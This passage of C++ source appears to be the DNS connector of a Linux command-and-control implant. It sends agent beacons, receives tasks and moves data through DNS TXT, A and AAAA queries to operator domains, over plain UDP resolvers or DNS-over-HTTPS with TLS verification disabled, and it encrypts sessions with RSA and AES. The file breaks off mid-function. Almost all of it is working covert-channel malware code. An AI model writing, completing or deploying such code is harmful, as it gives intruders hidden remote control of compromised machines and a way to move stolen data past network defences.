#include "ConnectorOpenMalleableDNS.h"
#include "Agent.h"
#include "DnsCodec.h"
#include "linux_compat.h"
#include "utils.h"
#include "../third_party/TinyRSA/TinyRSA.h"

#include <sys/select.h>
#include <sys/ioctl.h>
#include <netdb.h>
#include <fcntl.h>
#include <time.h>
#include <curl/curl.h>

extern "C" {
#define AES_init_ctx ConnDNS_AES_init_ctx
#define AES_init_ctx_iv ConnDNS_AES_init_ctx_iv
#define AES_ctx_set_iv ConnDNS_AES_ctx_set_iv
#define AES_ECB_encrypt ConnDNS_AES_ECB_encrypt
#define AES_ECB_decrypt ConnDNS_AES_ECB_decrypt
#define AES_CBC_encrypt_buffer ConnDNS_AES_CBC_encrypt_buffer
#define AES_CBC_decrypt_buffer ConnDNS_AES_CBC_decrypt_buffer
#define AES_CTR_xcrypt_buffer ConnDNS_AES_CTR_xcrypt_buffer
#include "../third_party/tiny-AES-c/aes.h"
#include "../third_party/tiny-AES-c/aes.c"
#undef AES_CTR_xcrypt_buffer
#undef AES_CBC_decrypt_buffer
#undef AES_CBC_encrypt_buffer
#undef AES_ECB_decrypt
#undef AES_ECB_encrypt
#undef AES_ctx_set_iv
#undef AES_init_ctx_iv
#undef AES_init_ctx
}

extern Agent* g_Agent;

static inline void WriteBE32(BYTE* dst, ULONG val) {
    dst[0] = (BYTE)(val >> 24);
    dst[1] = (BYTE)(val >> 16);
    dst[2] = (BYTE)(val >> 8);
    dst[3] = (BYTE)(val);
}

static inline ULONG ReadBE32(const BYTE* src) {
    return ((ULONG)src[0] << 24) | ((ULONG)src[1] << 16) | ((ULONG)src[2] << 8) | (ULONG)src[3];
}

static inline ULONG ReadLE32(const BYTE* src) {
    return (ULONG)src[0] | ((ULONG)src[1] << 8) | ((ULONG)src[2] << 16) | ((ULONG)src[3] << 24);
}

static inline BOOL LooksLikeTaskBuffer(BYTE* data, ULONG size) {
    if (!data || size < 4)
        return FALSE;
    ULONG taskSize = ReadLE32(data);
    return taskSize <= size - 4 && taskSize + 4 == size;
}

static ULONG GetTickCountMs()
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (ULONG)(ts.tv_sec * 1000 + ts.tv_nsec / 1000000);
}

static ULONG DnsNow()
{
    return GetTickCountMs();
}

static void DnsDelay(ULONG ms)
{
    mySleep(ms);
}

static void CopyFirstDnsName(CHAR* dst, ULONG dstSize, const CHAR* src)
{
    if (!dst || !dstSize)
        return;

    dst[0] = 0;
    if (!src)
        return;

    while (*src == ' ' || *src == '\t' || *src == '\r' || *src == '\n')
        ++src;

    ULONG written = 0;
    while (*src && *src != ',' && *src != ';' && *src != ' ' && *src != '\t' && *src != '\r' && *src != '\n' && written + 1 < dstSize) {
        CHAR ch = *src++;
        if (ch >= 'A' && ch <= 'Z')
            ch = (CHAR)(ch - 'A' + 'a');
        dst[written++] = ch;
    }

    while (written > 0 && dst[written - 1] == '.')
        --written;
    dst[written] = 0;
}

static void FillRandomBytes(BYTE* buffer, ULONG size)
{
    for (ULONG i = 0; i < size; i++)
        buffer[i] = (BYTE)(GenerateRandom32() & 0xff);
}

static const CHAR* DNSRotationModeName(ULONG mode)
{
    if (mode == ROTATION_MODE_FALLBACK)
        return "fallback";
    if (mode == ROTATION_MODE_RANDOM)
        return "random";
    return "round_robin";
}

static BOOL Pkcs7Pad(BYTE* data, ULONG dataSize, BYTE** out, ULONG* outSize)
{
    ULONG pad = AES_BLOCKLEN - (dataSize % AES_BLOCKLEN);
    *outSize = dataSize + pad;
    *out = (BYTE*)MemAllocLocal(*outSize);
    if (!*out)
        return FALSE;
    if (data && dataSize)
        memcpy(*out, data, dataSize);
    for (ULONG i = dataSize; i < *outSize; i++)
        (*out)[i] = (BYTE)pad;
    return TRUE;
}

static BOOL Pkcs7Unpad(BYTE* data, ULONG dataSize, ULONG* outSize)
{
    if (!data || dataSize == 0 || (dataSize % AES_BLOCKLEN) != 0)
        return FALSE;
    BYTE pad = data[dataSize - 1];
    if (pad == 0 || pad > AES_BLOCKLEN || pad > dataSize)
        return FALSE;
    for (ULONG i = dataSize - pad; i < dataSize; i++) {
        if (data[i] != pad)
            return FALSE;
    }
    *outSize = dataSize - pad;
    return TRUE;
}

static BOOL BuildSessionEnvelope(BYTE* plain, ULONG plainSize, BYTE* aesKey, CHAR* rsaN, CHAR* rsaE, BYTE** out, ULONG* outSize)
{
    if (!aesKey || !rsaN || !rsaE || !out || !outSize)
        return FALSE;

    BYTE iv[AES_BLOCKLEN] = {0};
    FillRandomBytes(iv, sizeof(iv));

    BYTE* padded = NULL;
    ULONG paddedSize = 0;
    if (!Pkcs7Pad(plain, plainSize, &padded, &paddedSize))
        return FALSE;

    struct AES_ctx aes;
    ConnDNS_AES_init_ctx_iv(&aes, aesKey, iv);
    ConnDNS_AES_CBC_encrypt_buffer(&aes, padded, paddedSize);

    TinyRSA rsa;
    BYTE rsaBlock[512] = {0};
    if (!rsa.encrypt_bytes(aesKey, 16, rsaE, rsaN, rsaBlock, sizeof(rsaBlock))) {
        MemFreeLocal((LPVOID*)&padded, paddedSize);
        return FALSE;
    }

    *outSize = 5 + AES_BLOCKLEN + sizeof(rsaBlock) + paddedSize;
    *out = (BYTE*)MemAllocLocal(*outSize);
    if (!*out) {
        MemFreeLocal((LPVOID*)&padded, paddedSize);
        return FALSE;
    }

    ULONG offset = 0;
    (*out)[offset++] = 'O';
    (*out)[offset++] = 'M';
    (*out)[offset++] = 1;
    (*out)[offset++] = (BYTE)((sizeof(rsaBlock) >> 8) & 0xff);
    (*out)[offset++] = (BYTE)(sizeof(rsaBlock) & 0xff);
    memcpy(*out + offset, iv, AES_BLOCKLEN);
    offset += AES_BLOCKLEN;
    memcpy(*out + offset, rsaBlock, sizeof(rsaBlock));
    offset += sizeof(rsaBlock);
    memcpy(*out + offset, padded, paddedSize);

    memset(iv, 0, sizeof(iv));
    memset(rsaBlock, 0, sizeof(rsaBlock));
    MemFreeLocal((LPVOID*)&padded, paddedSize);
    return TRUE;
}

static BOOL EncryptSessionData(BYTE* plain, ULONG plainSize, BYTE* aesKey, BYTE** out, ULONG* outSize)
{
    if (!aesKey || !out || !outSize)
        return FALSE;

    BYTE iv[AES_BLOCKLEN] = {0};
    FillRandomBytes(iv, sizeof(iv));

    BYTE* padded = NULL;
    ULONG paddedSize = 0;
    if (!Pkcs7Pad(plain, plainSize, &padded, &paddedSize))
        return FALSE;

    struct AES_ctx aes;
    ConnDNS_AES_init_ctx_iv(&aes, aesKey, iv);
    ConnDNS_AES_CBC_encrypt_buffer(&aes, padded, paddedSize);

    *outSize = AES_BLOCKLEN + paddedSize;
    *out = (BYTE*)MemAllocLocal(*outSize);
    if (!*out) {
        MemFreeLocal((LPVOID*)&padded, paddedSize);
        return FALSE;
    }
    memcpy(*out, iv, AES_BLOCKLEN);
    memcpy(*out + AES_BLOCKLEN, padded, paddedSize);
    memset(iv, 0, sizeof(iv));
    MemFreeLocal((LPVOID*)&padded, paddedSize);
    return TRUE;
}

static BOOL DecryptSessionData(BYTE* data, ULONG dataSize, BYTE* aesKey, BYTE** out, ULONG* outSize)
{
    if (!data || !aesKey || dataSize < AES_BLOCKLEN * 2 || ((dataSize - AES_BLOCKLEN) % AES_BLOCKLEN) != 0)
        return FALSE;

    ULONG cipherSize = dataSize - AES_BLOCKLEN;
    BYTE* plain = (BYTE*)MemAllocLocal(cipherSize);
    if (!plain)
        return FALSE;
    memcpy(plain, data + AES_BLOCKLEN, cipherSize);

    struct AES_ctx aes;
    ConnDNS_AES_init_ctx_iv(&aes, aesKey, data);
    ConnDNS_AES_CBC_decrypt_buffer(&aes, plain, cipherSize);

    ULONG plainSize = 0;
    if (!Pkcs7Unpad(plain, cipherSize, &plainSize)) {
        MemFreeLocal((LPVOID*)&plain, cipherSize);
        return FALSE;
    }
    *out = plain;
    *outSize = plainSize;
    return TRUE;
}

static USHORT ParseQtypeCode(const CHAR* qtypeStr) {
    if (!qtypeStr || !qtypeStr[0])
        return 16; // TXT default
    CHAR qt[8];
    memset(qt, 0, sizeof(qt));
    int qi = 0;
    while (qtypeStr[qi] && qi < (int)sizeof(qt) - 1) {
        CHAR c = qtypeStr[qi];
        if (c >= 'a' && c <= 'z')
            c = (CHAR)(c - 'a' + 'A');
        qt[qi++] = c;
    }
    qt[qi] = '\0';
    if (qt[0] == 'A' && qt[1] == '\0')
        return 1;
    if (qt[0] == 'A' && qt[1] == 'A' && qt[2] == 'A' && qt[3] == 'A' && qt[4] == '\0')
        return 28;
    return 16;
}

// Curl write callback for DoH responses
struct CurlWriteData {
    BYTE* buffer;
    ULONG size;
    ULONG capacity;
};

static size_t CurlWriteCallback(void* contents, size_t size, size_t nmemb, void* userp)
{
    size_t realSize = size * nmemb;
    CurlWriteData* mem = (CurlWriteData*)userp;

    if (mem->size + realSize > mem->capacity)
        realSize = mem->capacity - mem->size;

    if (realSize > 0) {
        memcpy(mem->buffer + mem->size, contents, realSize);
        mem->size += (ULONG)realSize;
    }

    return size * nmemb;
}

void* ConnectorOpenMalleableDNS::operator new(size_t sz)
{
    void* p = MemAllocLocal(sz);
    return p;
}

void ConnectorOpenMalleableDNS::operator delete(void* p) noexcept
{
    MemFreeLocal(&p, sizeof(ConnectorOpenMalleableDNS));
}

ConnectorOpenMalleableDNS::ConnectorOpenMalleableDNS()
{
    // No function pointer tables needed on Linux - all calls are direct
}

ConnectorOpenMalleableDNS::~ConnectorOpenMalleableDNS()
{
    CloseConnector();
}

// Socket initialization (allocate reusable buffers)
BOOL ConnectorOpenMalleableDNS::InitSock()
{
    if (this->sockInitialized)
        return TRUE;

    // Allocate reusable buffers
    if (!this->queryBuffer)
        this->queryBuffer = (BYTE*)MemAllocLocal(kQueryBufferSize);
    if (!this->respBuffer)
        this->respBuffer = (BYTE*)MemAllocLocal(kRespBufferSize);

    this->sockInitialized = TRUE;
    return TRUE;
}

// Socket cleanup (called on close)
void ConnectorOpenMalleableDNS::CleanupSock()
{
    if (this->cachedSocket != INVALID_SOCKET) {
        close(this->cachedSocket);
        this->cachedSocket = INVALID_SOCKET;
    }

    if (this->queryBuffer) {
        MemFreeLocal((LPVOID*)&this->queryBuffer, kQueryBufferSize);
        this->queryBuffer = NULL;
    }
    if (this->respBuffer) {
        MemFreeLocal((LPVOID*)&this->respBuffer, kRespBufferSize);
        this->respBuffer = NULL;
    }

    this->sockInitialized = FALSE;
}

BOOL ConnectorOpenMalleableDNS::InitDoH()
{
    if (this->dohInitialized)
        return TRUE;

    this->curlHandle = curl_easy_init();
    if (!this->curlHandle)
        return FALSE;

    this->dohInitialized = TRUE;
    return TRUE;
}

void ConnectorOpenMalleableDNS::CleanupDoH()
{
    if (this->curlHandle) {
        curl_easy_cleanup(this->curlHandle);
        this->curlHandle = NULL;
    }
    this->dohInitialized = FALSE;
}

void ConnectorOpenMalleableDNS::ParseDohResolvers(const CHAR* dohResolvers)
{
    this->dohResolverCount = 0;
    memset(this->dohResolverList, 0, sizeof(this->dohResolverList));
    for (ULONG i = 0; i < kMaxResolvers; ++i) {
        this->dohResolverFailCount[i] = 0;
        this->dohResolverDisabledUntil[i] = 0;
    }

    if (!dohResolvers || !dohResolvers[0])
        return;

    // Copy to temporary buffer for parsing
    CHAR tempBuf[1024];
    StrLCopyA(tempBuf, dohResolvers, sizeof(tempBuf));

    CHAR* p = tempBuf;
    while (*p && this->dohResolverCount < kMaxResolvers) {
        // Skip whitespace and separators
        while (*p == ' ' || *p == '\t' || *p == ',' || *p == ';' || *p == '\r' || *p == '\n') ++p;
        if (!*p) break;

        // Find end of URL
        CHAR* urlStart = p;
        while (*p && *p != ',' && *p != ';' && *p != ' ' && *p != '\t' && *p != '\r' && *p != '\n') ++p;
        CHAR savedChar = *p;
        if (*p) *p = '\0';

        // Parse URL: https://host/path or https://host:port/path
        DohResolverInfo* info = &this->dohResolverList[this->dohResolverCount];
        info->port = 443;  // Default HTTPS port

        CHAR* hostStart = urlStart;
        // Skip "https://" prefix if present
        if (hostStart[0] == 'h' && hostStart[1] == 't' && hostStart[2] == 't' && hostStart[3] == 'p') {
            hostStart += 4;
            if (*hostStart == 's') hostStart++;
            if (hostStart[0] == ':' && hostStart[1] == '/' && hostStart[2] == '/') {
                hostStart += 3;
            }
        }

        // Find path separator
        CHAR* pathStart = hostStart;
        while (*pathStart && *pathStart != '/' && *pathStart != ':') ++pathStart;

        // Check for port
        if (*pathStart == ':') {
            *pathStart = '\0';
            StrLCopyA(info->host, hostStart, sizeof(info->host));
            pathStart++;
            info->port = 0;
            while (*pathStart >= '0' && *pathStart <= '9') {
                info->port = info->port * 10 + (*pathStart - '0');
                pathStart++;
            }
            if (info->port == 0)
                info->port = 443;
        }
        else {
            CHAR savedPath = *pathStart;
            *pathStart = '\0';
            StrLCopyA(info->host, hostStart, sizeof(info->host));
            *pathStart = savedPath;
        }

        // Copy path (default to /dns-query)
        if (*pathStart == '/')
            StrLCopyA(info->path, pathStart, sizeof(info->path));
        else
            StrLCopyA(info->path, "/dns-query", sizeof(info->path));

        if (info->host[0])
            this->dohResolverCount++;

        if (savedChar) {
            *p = savedChar;
            p++;
        }
    }
}

// Build DNS wire format query
BOOL ConnectorOpenMalleableDNS::BuildDnsWireQuery(const CHAR* qname, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outLen)
{
    if (!outBuf || outBufSize < 512 || !outLen)
        return FALSE;

    *outLen = 0;
    memset(outBuf, 0, outBufSize);

    // DNS header
    USHORT id = (USHORT)(DnsNow() & 0xFFFF);
    outBuf[0] = (BYTE)(id >> 8);
    outBuf[1] = (BYTE)(id & 0xFF);
    outBuf[2] = 0x01;  // RD flag
    outBuf[3] = 0x00;
    outBuf[4] = 0x00;
    outBuf[5] = 0x01;  // QDCOUNT = 1

    ULONG offset = 12;

    // Encode query name
    int nameLen = DnsCodec::EncodeName(qname, outBuf + offset, outBufSize - offset - 4);
    if (nameLen < 0)
        return FALSE;
    offset += nameLen;

    USHORT qtypeCode = ParseQtypeCode(qtypeStr);

    outBuf[offset++] = (BYTE)(qtypeCode >> 8);
    outBuf[offset++] = (BYTE)(qtypeCode & 0xFF);
    outBuf[offset++] = 0x00;
    outBuf[offset++] = 0x01;  // IN class

    *outLen = offset;
    return TRUE;
}

// Parse DNS wire format response (reuse logic from QuerySingle)
BOOL ConnectorOpenMalleableDNS::ParseDnsWireResponse(BYTE* response, ULONG respLen, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outSize)
{
    *outSize = 0;
    if (!response || respLen <= 12 || !outBuf)
        return FALSE;

    USHORT qtypeCode = ParseQtypeCode(qtypeStr);

    // Parse DNS response
    int qdcount = (response[4] << 8) | response[5];
    int ancount = (response[6] << 8) | response[7];
    int pos = 12;

    // Skip questions
    for (int qi = 0; qi < qdcount; ++qi) {
        while (pos < (int)respLen && response[pos] != 0) {
            if ((response[pos] & 0xC0) == 0xC0) {
                pos += 2;
                break;
            }
            pos += response[pos] + 1;
        }
        pos++;
        pos += 4;
    }

    // Parse answers
    ULONG written = 0;
    for (int ai = 0; ai < ancount; ++ai) {
        if (pos + 12 > (int)respLen)
            return FALSE;
        if ((response[pos] & 0xC0) == 0xC0)
            pos += 2;
        else {
            while (pos < (int)respLen && response[pos] != 0) {
                pos += response[pos] + 1;
            }
            pos++;
        }
        USHORT type = (response[pos] << 8) | response[pos + 1];
        pos += 2;
        pos += 2; // class
        pos += 4; // TTL
        USHORT rdlen = (response[pos] << 8) | response[pos + 1];
        pos += 2;
        if (pos + rdlen > (int)respLen)
            return FALSE;

        if (qtypeCode == 16 && type == 16 && rdlen > 0) {
            // TXT record
            USHORT consumed = 0;
            ULONG txtWritten = 0;
            while (consumed < rdlen) {
                if (pos + consumed >= (int)respLen)
                    break;
                BYTE txtLen = response[pos + consumed];
                consumed++;
                if (consumed + txtLen > rdlen)
                    break;
                if (txtLen > 0 && txtWritten + txtLen <= outBufSize) {
                    memcpy(outBuf + txtWritten, response + pos + consumed, txtLen);
                    txtWritten += txtLen;
                }
                consumed += txtLen;
            }
            if (txtWritten > 0) {
                *outSize = txtWritten;
                return TRUE;
            }
        }
        else if (qtypeCode == 1 && type == 1 && rdlen >= 4) {
            // A record
            if (written + 4 <= outBufSize) {
                memcpy(outBuf + written, response + pos, 4);
                written += 4;
            }
        }
        else if (qtypeCode == 28 && type == 28 && rdlen >= 16) {
            // AAAA record
            if (written + 16 <= outBufSize) {
                memcpy(outBuf + written, response + pos, 16);
                written += 16;
            }
        }
        pos += rdlen;
    }

    if ((qtypeCode == 1 || qtypeCode == 28) && written > 0) {
        *outSize = written;
        return TRUE;
    }

    return FALSE;
}

// Single DoH query via HTTPS POST using libcurl
BOOL ConnectorOpenMalleableDNS::QueryDoH(const CHAR* qname, const DohResolverInfo* resolver, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outSize)
{
    *outSize = 0;
    if (!this->dohInitialized && !InitDoH())
        return FALSE;

    if (!resolver || !resolver->host[0] || !this->curlHandle)
        return FALSE;

    // Build DNS wire format query
    BYTE dnsQuery[512];
    ULONG queryLen = 0;
    if (!BuildDnsWireQuery(qname, qtypeStr, dnsQuery, sizeof(dnsQuery), &queryLen))
        return FALSE;

    // Build URL
    CHAR url[512];
    if (resolver->port == 443)
        snprintf(url, sizeof(url), "https://%s%s", resolver->host, resolver->path);
    else
        snprintf(url, sizeof(url), "https://%s:%d%s", resolver->host, (int)resolver->port, resolver->path);

    // Prepare response buffer
    CurlWriteData writeData;
    memset(&writeData, 0, sizeof(writeData));
    writeData.buffer = (BYTE*)MemAllocLocal(4096);
    if (!writeData.buffer)
        return FALSE;
    writeData.capacity = 4096;
    writeData.size = 0;

    // Reset curl handle for reuse
    curl_easy_reset(this->curlHandle);

    // Set headers
    struct curl_slist* headers = NULL;
    headers = curl_slist_append(headers, "Content-Type: application/dns-message");
    headers = curl_slist_append(headers, "Accept: application/dns-message");

    curl_easy_setopt(this->curlHandle, CURLOPT_URL, url);
    curl_easy_setopt(this->curlHandle, CURLOPT_POST, 1L);
    curl_easy_setopt(this->curlHandle, CURLOPT_POSTFIELDS, dnsQuery);
    curl_easy_setopt(this->curlHandle, CURLOPT_POSTFIELDSIZE, (long)queryLen);
    curl_easy_setopt(this->curlHandle, CURLOPT_HTTPHEADER, headers);
    curl_easy_setopt(this->curlHandle, CURLOPT_WRITEFUNCTION, CurlWriteCallback);
    curl_easy_setopt(this->curlHandle, CURLOPT_WRITEDATA, &writeData);
    curl_easy_setopt(this->curlHandle, CURLOPT_SSL_VERIFYPEER, 0L);
    curl_easy_setopt(this->curlHandle, CURLOPT_SSL_VERIFYHOST, 0L);
    curl_easy_setopt(this->curlHandle, CURLOPT_TIMEOUT, 10L);
    curl_easy_setopt(this->curlHandle, CURLOPT_NOSIGNAL, 1L);

    if (this->profile.user_agent)
        curl_easy_setopt(this->curlHandle, CURLOPT_USERAGENT, (const char*)this->profile.user_agent);

    CURLcode res = curl_easy_perform(this->curlHandle);
    BOOL result = FALSE;

    if (res == CURLE_OK) {
        long httpCode = 0;
        curl_easy_getinfo(this->curlHandle, CURLINFO_RESPONSE_CODE, &httpCode);
        if (httpCode == 200 && writeData.size > 12) {
            result = ParseDnsWireResponse(writeData.buffer, writeData.size, qtypeStr, outBuf, outBufSize, outSize);
        }
    }

    curl_slist_free_all(headers);
    if (writeData.buffer)
        MemFreeLocal((LPVOID*)&writeData.buffer, writeData.capacity);

    return result;
}

BOOL ConnectorOpenMalleableDNS::QueryDoHWithRotation(const CHAR* qname, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outSize)
{
    if (!outSize)
        return FALSE;
    *outSize = 0;

    if (this->dohResolverCount == 0)
        return FALSE;

    for (ULONG i = 0; i < this->dohResolverCount; ++i) {
        ULONG idx = (this->currentDohResolverIndex + i) % this->dohResolverCount;
        DohResolverInfo* resolver = &this->dohResolverList[idx];
        if (!resolver->host[0]) continue;

        ULONG nowTick = DnsNow();
        if (this->dohResolverDisabledUntil[idx] && nowTick < this->dohResolverDisabledUntil[idx])
            continue;

        if (QueryDoH(qname, resolver, qtypeStr, outBuf, outBufSize, outSize)) {
            this->currentDohResolverIndex = idx;
            this->dohResolverFailCount[idx] = 0;
            this->dohResolverDisabledUntil[idx] = 0;
            return TRUE;
        }

        this->dohResolverFailCount[idx]++;

        if (this->dohResolverFailCount[idx] >= kMaxFailCount) {
            ULONG backoff = 30000;
            if (this->sleepDelaySeconds > 0) {
                ULONG b = this->sleepDelaySeconds * 2000;
                if (b < 5000) b = 5000;
                if (b > 30000) b = 30000;
                backoff = b;
            }
            ULONG currentTick = DnsNow();
            ULONG jitter = currentTick & 0x0FFF;
            this->dohResolverDisabledUntil[idx] = currentTick + backoff + jitter;
            this->dohResolverFailCount[idx] = 0;
        }
    }
    return FALSE;
}

// Get socket (reuse cached or create new)
SOCKET ConnectorOpenMalleableDNS::GetSocket()
{
    if (this->cachedSocket != INVALID_SOCKET)
        return this->cachedSocket;

    this->cachedSocket = socket(AF_INET, SOCK_DGRAM, 0);
    return this->cachedSocket;
}

// Release socket (keep cached unless forced close)
void ConnectorOpenMalleableDNS::ReleaseSocket(SOCKET s, BOOL forceClose)
{
    if (s == INVALID_SOCKET)
        return;

    if (forceClose) {
        close(s);
        if (s == this->cachedSocket)
            this->cachedSocket = INVALID_SOCKET;
    }
    // If not forced, keep socket cached for reuse
}

// Private helper: Initialize DNS metadata header
void ConnectorOpenMalleableDNS::MetaV1Init(DNS_META_V1* h)
{
    if (!h)
        return;
    h->version = 1;
    h->metaFlags = 0;
    h->reserved = 0;
    h->downAckOffset = 0;
}

// Private helper: Build wire sequence number
ULONG ConnectorOpenMalleableDNS::BuildWireSeq(ULONG logicalSeq, ULONG signalBits)
{
    ULONG seqCounter = logicalSeq & 0x0FFF;
    ULONG sig = signalBits & 0x0F;
    return (sig << 12) | seqCounter;
}

// Private helper: Parse resolver list
void ConnectorOpenMalleableDNS::ParseResolvers(const CHAR* resolvers)
{
    this->resolverCount = 0;
    memset(this->rawResolvers, 0, sizeof(this->rawResolvers));
    for (ULONG i = 0; i < kMaxResolvers; ++i) {
        this->resolverList[i] = NULL;
        this->resolverFailCount[i] = 0;
        this->resolverDisabledUntil[i] = 0;
    }

    if (resolvers && resolvers[0])
        StrLCopyA(this->rawResolvers, resolvers, sizeof(this->rawResolvers));
    else
        StrLCopyA(this->rawResolvers, (CHAR*)"8.8.8.8,1.1.1.1,9.9.9.9", sizeof(this->rawResolvers));
    CHAR* p = this->rawResolvers;
    while (*p && this->resolverCount < kMaxResolvers) {
        while (*p == ' ' || *p == '\t' || *p == ',' || *p == ';' || *p == '\r' || *p == '\n') ++p;
        if (!*p)
            break;
        this->resolverList[this->resolverCount++] = p;
        while (*p && *p != ',' && *p != ';' && *p != ' ' && *p != '\t' && *p != '\r' && *p != '\n') ++p;
        if (*p) *p++ = '\0';
    }
}

// Private helper: Build ACK data buffer
void ConnectorOpenMalleableDNS::BuildAckData(BYTE* ackData, ULONG ackOffset, ULONG nonce, ULONG taskNonce)
{
    WriteBE32(ackData, ackOffset);
    WriteBE32(ackData + 4, nonce);
    WriteBE32(ackData + 8, taskNonce);
}

// Private helper: Reset download state
void ConnectorOpenMalleableDNS::ResetDownload()
{
    if (this->downBuf && this->downTotal) {
        MemFreeLocal((LPVOID*)&this->downBuf, this->downTotal);
    }
    this->downBuf = NULL;
    this->downTotal = 0;
    this->downFilled = 0;
    this->downAckOffset = 0;
    this->downTaskNonce = 0;
    this->hasPendingTasks = FALSE;
}

// Reset upload state for retry
void ConnectorOpenMalleableDNS::ResetUploadState()
{
    memset(this->confirmedOffsets, 0, sizeof(this->confirmedOffsets));
    this->confirmedCount = 0;
    this->lastAckNextExpected = 0;
    this->uploadNeedsReset = FALSE;
    this->uploadStartTime = 0;
}

// Check if offset was confirmed by server
BOOL ConnectorOpenMalleableDNS::IsOffsetConfirmed(ULONG offset)
{
    for (ULONG i = 0; i < this->confirmedCount && i < kMaxTrackedOffsets; i++) {
        if (this->confirmedOffsets[i] == offset)
            return TRUE;
    }
    return FALSE;
}

// Mark offset as confirmed
void ConnectorOpenMalleableDNS::MarkOffsetConfirmed(ULONG offset)
{
    if (this->confirmedCount >= kMaxTrackedOffsets)
        return;
    if (!IsOffsetConfirmed(offset))
        this->confirmedOffsets[this->confirmedCount++] = offset;
}

// Parse PUT ACK response from A record
// Format: [flags:1][nextExpectedOff:3 (big-endian 24-bit)]
// Flags: 0x01 = complete, 0x02 = needs_reset
BOOL ConnectorOpenMalleableDNS::ParsePutAckResponse(BYTE* response, ULONG respLen, ULONG* outNextExpected, BOOL* outComplete, BOOL* outNeedsReset)
{
    if (!response || respLen < 4)
        return FALSE;

    // Response should be 4 bytes (A record IP)
    BYTE flags = response[0];
    ULONG nextExpected = ((ULONG)response[1] << 16) | ((ULONG)response[2] << 8) | (ULONG)response[3];

    if (outComplete)
        *outComplete = (flags & 0x01) ? TRUE : FALSE;
    if (outNeedsReset)
        *outNeedsReset = (flags & 0x02) ? TRUE : FALSE;
    if (outNextExpected)
        *outNextExpected = nextExpected;
    return TRUE;
}

// Private helper: Single DNS query via UDP
BOOL ConnectorOpenMalleableDNS::QuerySingle(const CHAR* qname, const CHAR* resolverIP, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outSize)
{
    if (!outSize)
        return FALSE;
    *outSize = 0;

    // Initialize socket buffers once (cached)
    if (!InitSock())
        return FALSE;

    // Get cached or new socket
    SOCKET s = GetSocket();
    if (s == INVALID_SOCKET)
        return FALSE;

    const CHAR* resolver = resolverIP;

    struct hostent* he = gethostbyname(resolver);
    if (!he || !he->h_addr_list || !he->h_addr_list[0]) {
        ReleaseSocket(s, TRUE);
        return FALSE;
    }

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = _htons(53);
    memcpy(&addr.sin_addr, he->h_addr_list[0], he->h_length);

    BYTE* query = this->queryBuffer;
    ULONG queryBufSize = kQueryBufferSize;
    BYTE stackQuery[4096];
    if (!query) {
        query = stackQuery;
        queryBufSize = sizeof(stackQuery);
    }
    ULONG queryLen = 0;
    if (!BuildDnsWireQuery(qname, qtypeStr, query, queryBufSize, &queryLen)) {
        ReleaseSocket(s, TRUE);
        return FALSE;
    }

    // Send query
    int sent = sendto(s, (const char*)query, queryLen, 0, (struct sockaddr*)&addr, sizeof(addr));
    if (sent != (int)queryLen) {
        ReleaseSocket(s, TRUE);
        return FALSE;
    }

    // Wait for response with timeout
    fd_set readfds;
    FD_ZERO(&readfds);
    FD_SET(s, &readfds);
    struct timeval timeout;
    timeout.tv_sec = kQueryTimeout;
    timeout.tv_usec = 0;

    int selResult = select(s + 1, &readfds, NULL, NULL, &timeout);
    if (selResult <= 0) {
        ReleaseSocket(s, TRUE);
        return FALSE;
    }

    // Receive response
    BYTE* resp = this->respBuffer;
    ULONG respBufSize = kRespBufferSize;
    BYTE stackResp[4096];
    if (!resp) {
        resp = stackResp;
        respBufSize = sizeof(stackResp);
    }

    socklen_t addrLen = sizeof(addr);
    int recvLen = recvfrom(s, (char*)resp, respBufSize, 0, (struct sockaddr*)&addr, &addrLen);

    ReleaseSocket(s, FALSE);

    if (recvLen <= 12)
        return FALSE;

    // Parse DNS response using shared helper
    return ParseDnsWireResponse(resp, (ULONG)recvLen, qtypeStr, outBuf, outBufSize, outSize);
}

BOOL ConnectorOpenMalleableDNS::SetProfile(void* profilePtr, BYTE* beat, ULONG beatSize)
{
    ProfileDNS profile = *(ProfileDNS*)profilePtr;
    this->profile = profile;
    this->sleepDelaySeconds = g_Agent ? g_Agent->config->sleep_delay : 0;
    this->rsa_public_n = (CHAR*)profile.rsa_public_n;
    this->rsa_public_e = (CHAR*)profile.rsa_public_e;

    ParseResolvers((CHAR*)profile.resolvers);

    ParseDohResolvers((CHAR*)profile.doh_resolvers);
    this->dnsMode = profile.dns_mode;
    this->rotationMode = profile.rotation_mode;
    if (this->rotationMode != ROTATION_MODE_ROUND_ROBIN &&
        this->rotationMode != ROTATION_MODE_FALLBACK &&
        this->rotationMode != ROTATION_MODE_RANDOM)
        this->rotationMode = ROTATION_MODE_ROUND_ROBIN;

    this->pktSize = profile.pkt_size ? profile.pkt_size : kDefaultPktSize;
    if (this->pktSize > kMaxPktSize)
        this->pktSize = kMaxPktSize;

    this->labelSize = profile.label_size ? profile.label_size : kDefaultLabelSize;
    if (this->labelSize == 0 || this->labelSize > kMaxLabelSize)
        this->labelSize = kDefaultLabelSize;

    this->domainCount = 0;
    this->currentDomainIndex = 0;
    for (ULONG i = 0; i < profile.domain_count && this->domainCount < kMaxDomains; i++) {
        if (profile.domains[i] && profile.domains[i][0]) {
            CopyFirstDnsName(this->domainList[this->domainCount], sizeof(this->domainList[0]), (CHAR*)profile.domains[i]);
            if (this->domainList[this->domainCount][0])
                this->domainCount++;
        }
    }

    StrLCopyA(this->qtype, (CHAR*)"TXT", sizeof(this->qtype));

    if (!beat || !beatSize || beatSize < 8)
        return FALSE;

    if (!this->rsa_public_n || !this->rsa_public_e || beatSize <= 64)
        return FALSE;

    ULONG agentId = ReadBE32(beat + 4);
    snprintf(this->sid, sizeof(this->sid), "%08lx", agentId);

    BYTE* sessionKey = beat + 48;
    this->plainBeat = (BYTE*)MemAllocLocal(beatSize);
    if (!this->plainBeat)
        return FALSE;
    memcpy(this->plainBeat, beat, beatSize);
    this->plainBeatSize = beatSize;

    if (!BuildSessionEnvelope(beat, beatSize, sessionKey, this->rsa_public_n, this->rsa_public_e, &this->hiBeat, &this->hiBeatSize))
        return FALSE;
    this->hiRetries = kMaxRetries;
    this->hiSent = FALSE;
    this->hiOffset = 0;

